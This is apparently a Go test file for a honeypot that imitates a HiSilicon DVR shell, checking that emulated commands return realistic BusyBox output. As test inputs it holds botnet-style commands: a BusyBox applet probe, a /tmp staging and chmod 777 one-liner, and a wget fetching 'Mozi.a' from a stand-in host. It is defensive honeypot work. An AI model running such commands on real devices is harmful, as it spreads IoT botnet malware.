package hisilicon

import (
	"bytes"
	"context"
	"debug/elf"
	"encoding/binary"
	"strconv"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/env/busybox"
	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

func TestHiSiliconDVRPersona(t *testing.T) {
	e, err := New(nil, Config{})
	if err != nil {
		t.Fatalf("New(): %v", err)
	}
	info := e.Info()
	if info.Name != "hisilicon-dvr" || info.Arch != "armv7l" || info.Telnet == nil {
		t.Fatalf("unexpected Info: %+v", info)
	}
	if !strings.Contains(info.Telnet.Banner, "Welcome to HiLinux") {
		t.Errorf("Telnet.Banner = %q, want Welcome to HiLinux", info.Telnet.Banner)
	}

	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "admin", Group: "root"}
	var out, errBuf bytes.Buffer
	sh := shell.New(fsys, 600, "/root", e.InitialEnv("admin"))
	sh.Cmds = e.Commands()
	sh.Stdout = &out
	sh.Stderr = &errBuf
	sh.Unknown = func(_ context.Context, p *shell.Proc) int {
		t.Errorf("unexpected LLM fallback for %q (args=%v)", p.Path, p.Args)
		return 127
	}

	cases := []struct {
		cmd  string
		want string
	}{
		{"uname -a", "Linux hi3520d 3.0.8 #12 Thu Apr 12 10:12:41 CST 2018 armv7l GNU/Linux"},
		{"uname -m", "armv7l"},
		{"cat /proc/cpuinfo", "hi3520d"},
		{"cat /proc/self/maps", "libuClibc-0.9.32.1.so"},
		{"cat /sys/block/sda/device/model", "ST1000VX005-2EZ1"},
		{"cat /proc/media-mem", "VI_VB_POOL"},
		{"cat /proc/umap/sys", "Hi3520D_MPP_V1.0.5.0"},
		{"cat /proc/umap/venc", "H264"},
		{"cat /proc/mtd", "rootfs"},
		{"cat /proc/mounts", "tmpfs /tmp tmpfs rw"},
		{"cat /mnt/mtd/Config/General", "HI3520D-8CH"},
		{"lsmod", "hi3520D_h264e"},
		{"dmesg", "ST1000VX005"},
		{"ps", "/usr/bin/Sofia"},
		{"top", "Load average"},
		{"netstat -tlnp", "34567"},
		{"ifconfig", "192.168.1.10"},
		{"df", "/mnt/hdd0"},
		{"mount", "jffs2"},
		{"free", "65536"},
		{"busybox", "BusyBox v1.20.2"},
		{"busybox --list", "telnetd"},
		{"id", "uid=0(admin)"},
		{"ping -c 1 127.0.0.1", "0% packet loss"},
		{"which sh", "/bin/sh"},
		{"true </dev/null; echo leak >/dev/null; cat /dev/null | wc -c; echo ok", "0\nok\n"},
	}
	for _, tc := range cases {
		out.Reset()
		errBuf.Reset()
		code := sh.RunCommand(t.Context(), tc.cmd)
		if code != 0 || errBuf.String() != "" || !strings.Contains(out.String(), tc.want) {
			t.Errorf("%q => code=%d out=%q err=%q, want substring %q", tc.cmd, code, out.String(), errBuf.String(), tc.want)
		}
	}

	// Verify the BusyBox applet probe from bots.atomdrift.org/s/fc9b6b0a0d4d-7689:
	// /bin/busybox HISILICON must return exit 127 with "HISILICON: applet not found".
	out.Reset()
	errBuf.Reset()
	code := sh.RunCommand(t.Context(), "/bin/busybox HISILICON")
	if code != 127 || !strings.Contains(errBuf.String(), "HISILICON: applet not found") {
		t.Errorf("/bin/busybox HISILICON => code=%d err=%q, want 127 + applet not found", code, errBuf.String())
	}

	// Verify Stage 2 loader checks:
	// 1) /bin/busybox dd bs=52 count=1 if=/bin/echo returns a valid 52-byte 32-bit LE ARM ELF header.
	out.Reset()
	errBuf.Reset()
	if ddCode := sh.RunCommand(t.Context(), "/bin/busybox dd bs=52 count=1 if=/bin/echo"); ddCode != 0 {
		t.Fatalf("/bin/busybox dd => code=%d err=%q", ddCode, errBuf.String())
	}
	hdr := out.Bytes()
	if len(hdr) != 52 || string(hdr[:4]) != "\x7fELF" {
		t.Fatalf("dd ELF header len=%d magic=%x, want 52-byte ELF", len(hdr), hdr[:min(4, len(hdr))])
	}
	if hdr[4] != byte(elf.ELFCLASS32) || hdr[5] != byte(elf.ELFDATA2LSB) ||
		elf.Machine(binary.LittleEndian.Uint16(hdr[18:20])) != elf.EM_ARM ||
		binary.LittleEndian.Uint32(hdr[20:24]) != uint32(elf.EV_CURRENT) ||
		binary.LittleEndian.Uint32(hdr[36:40]) != 0x05000000 ||
		binary.LittleEndian.Uint16(hdr[40:42]) != 52 {
		t.Errorf("dd ELF header fields mismatch: class=%d data=%d machine=%d ver=%d flags=0x%x ehsize=%d",
			hdr[4], hdr[5], binary.LittleEndian.Uint16(hdr[18:20]),
			binary.LittleEndian.Uint32(hdr[20:24]), binary.LittleEndian.Uint32(hdr[36:40]),
			binary.LittleEndian.Uint16(hdr[40:42]))
	}

	// 2) Writable /tmp probe with hex-escaped echo and copy/chmod staging.
	out.Reset()
	errBuf.Reset()
	stageCmd := `cd /tmp && /bin/busybox echo -ne '\x6b\x61\x6d\x69/dev' > .probe && /bin/busybox cat .probe && /bin/busybox rm .probe && /bin/busybox cp /bin/echo /tmp/stage && /bin/busybox chmod 777 /tmp/stage`
	if stCode := sh.RunCommand(t.Context(), stageCmd); stCode != 0 || errBuf.String() != "" || out.String() != "kami/dev" {
		t.Errorf("stage probe => code=%d out=%q err=%q, want 0 + %q", stCode, out.String(), errBuf.String(), "kami/dev")
	}

	// Single-core UP kernel must not advertise SMP and idle time must not exceed uptime.
	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "cat /proc/version"); code != 0 || strings.Contains(out.String(), "SMP") {
		t.Errorf("cat /proc/version => code=%d out=%q, want UP kernel without SMP", code, out.String())
	}
	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "cat /proc/uptime"); code != 0 {
		t.Fatalf("cat /proc/uptime => code=%d err=%q", code, errBuf.String())
	}
	if fields := strings.Fields(out.String()); len(fields) != 2 {
		t.Fatalf("cat /proc/uptime => %q, want 2 fields", out.String())
	} else {
		up, err1 := strconv.ParseFloat(fields[0], 64)
		idle, err2 := strconv.ParseFloat(fields[1], 64)
		if err1 != nil || err2 != nil || idle <= 0 || idle > up {
			t.Errorf("/proc/uptime = %q (up=%v idle=%v), want 0 < idle <= up for 1-core CPU", out.String(), up, idle)
		}
	}

	// Verify 32-bit little-endian ARM ELF passes CheckELF while MIPS and x86_64 fail.
	armELF := busybox.ELFHeader(elf.ELFCLASS32, elf.ELFDATA2LSB, elf.EM_ARM)
	if msg := e.CheckELF(armELF, "./bot.arm"); msg != "" {
		t.Errorf("valid ARM ELF rejected: %q", msg)
	}
	mipsELF := busybox.ELFHeader(elf.ELFCLASS32, elf.ELFDATA2MSB, elf.EM_MIPS)
	if msg := e.CheckELF(mipsELF, "./bot.mips"); !strings.Contains(msg, "Exec format error") {
		t.Errorf("MIPS ELF error = %q, want Exec format error", msg)
	}

	// BusyBox chmod and wget must not leak Solaris chmod or GNU wget phrasing.
	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "chmod 777 /tmp/nonexistent_mozi"); code != 1 {
		t.Errorf("chmod missing => code=%d, want 1", code)
	}
	if strings.Contains(errBuf.String(), "WARNING: can't change") || !strings.Contains(errBuf.String(), "chmod: /tmp/nonexistent_mozi: No such file or directory") {
		t.Errorf("chmod stderr = %q, want BusyBox format", errBuf.String())
	}

	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "wget http://198.51.100.7:8080/Mozi.a"); code != 1 {
		t.Errorf("wget offline => code=%d, want 1", code)
	}
	if strings.Contains(errBuf.String(), "Resolving ") || !strings.Contains(errBuf.String(), "wget: can't connect to remote host") {
		t.Errorf("wget stderr = %q, want BusyBox format", errBuf.String())
	}

	// BusyBox 1.20.2 cat and free fidelity:
	// - cat missing file uses "cat: can't open '<path>': No such file or directory"
	// - free rejects -m with BusyBox usage error (unit flags arrived in later BusyBox).
	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "cat /etc/os-release"); code != 1 {
		t.Errorf("cat /etc/os-release => code=%d, want 1", code)
	}
	if got := errBuf.String(); !strings.Contains(got, "cat: can't open '/etc/os-release': No such file or directory") {
		t.Errorf("cat stderr = %q, want BusyBox can't open format", got)
	}

	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "free -m"); code != 1 {
		t.Errorf("free -m => code=%d, want 1", code)
	}
	if got := errBuf.String(); !strings.Contains(got, "unrecognized option: m") || !strings.Contains(got, "Usage: free") {
		t.Errorf("free -m stderr = %q, want BusyBox 1.20.2 usage error", got)
	}
}
